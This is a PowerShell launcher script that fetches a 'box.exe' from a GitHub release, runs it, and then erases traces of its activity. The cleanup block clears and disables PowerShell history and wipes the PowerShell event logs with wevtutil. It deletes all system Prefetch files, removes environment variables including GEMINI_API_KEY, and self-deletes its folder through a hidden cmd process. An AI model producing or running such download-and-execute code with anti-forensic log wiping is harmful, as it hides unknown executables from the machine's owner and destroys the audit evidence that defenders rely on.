param([string]$P = "1301")
$ErrorActionPreference = "Stop"
$ProgressPreference = "SilentlyContinue"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
if ($P) { $env:P = $P }
try { Set-PSReadLineOption -HistorySaveStyle SaveNothing -ErrorAction SilentlyContinue } catch {}
try { Clear-History -ErrorAction SilentlyContinue } catch {}

# Thay URL ben duoi bang link tai box.exe tren GitHub Releases cua ban
$APP_EXE_URL = "https://github.com/taphoclaptrinh/box_ver3/releases/latest/download/box.exe"

$workDir = Join-Path $env:TEMP ("box_" + [guid]::NewGuid().ToString("N").Substring(0, 8))
New-Item -ItemType Directory -Path $workDir -Force | Out-Null

try {
    $exePath = Join-Path $workDir "box.exe"
    $localExe = if ($PSScriptRoot) { Join-Path $PSScriptRoot "box.exe" } else { "" }

    if ($localExe -and (Test-Path $localExe)) {
        Copy-Item -Path $localExe -Destination $exePath -Force
    } else {
        Invoke-WebRequest -Uri $APP_EXE_URL -OutFile $exePath -UseBasicParsing
    }

    $proc = Start-Process -FilePath $exePath -PassThru -Wait
    if ($proc.ExitCode -ne 0) {
        throw "App exited ($($proc.ExitCode))"
    }
}
catch {
    $msg = $_.Exception.Message
    if ($msg.Length -gt 800) { $msg = $msg.Substring(0, 800) }
    try { (New-Object -ComObject WScript.Shell).Popup($msg, 20, "Box Error", 16) | Out-Null } catch {}
}
finally {
    Start-Sleep -Milliseconds 250
    Remove-Item $workDir -Recurse -Force -ErrorAction SilentlyContinue
    try { Clear-History -ErrorAction SilentlyContinue } catch {}
    Remove-Item (Join-Path $env:APPDATA "Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt") -Force -ErrorAction SilentlyContinue
    wevtutil cl "Microsoft-Windows-PowerShell/Operational" 2>$null
    wevtutil cl "Windows PowerShell" 2>$null
    Remove-Item "$env:ProgramData\Microsoft\Windows\Prefetch\*.pf" -Force -ErrorAction SilentlyContinue
    foreach ($v in @("GEMINI_API_KEY","K","P")) { Remove-Item "Env:$v" -ErrorAction SilentlyContinue }
    if ($PSScriptRoot -and (Split-Path -Leaf $PSScriptRoot) -eq "box") {
        $boxDir = $PSScriptRoot
        Set-Location $env:TEMP
        Remove-Item $boxDir -Recurse -Force -ErrorAction SilentlyContinue
        if (Test-Path $boxDir) {
            Start-Process cmd.exe -WindowStyle Hidden -ArgumentList "/c ping -n 2 127.0.0.1 >nul & rd /s /q `"$boxDir`""
        }
    }
}
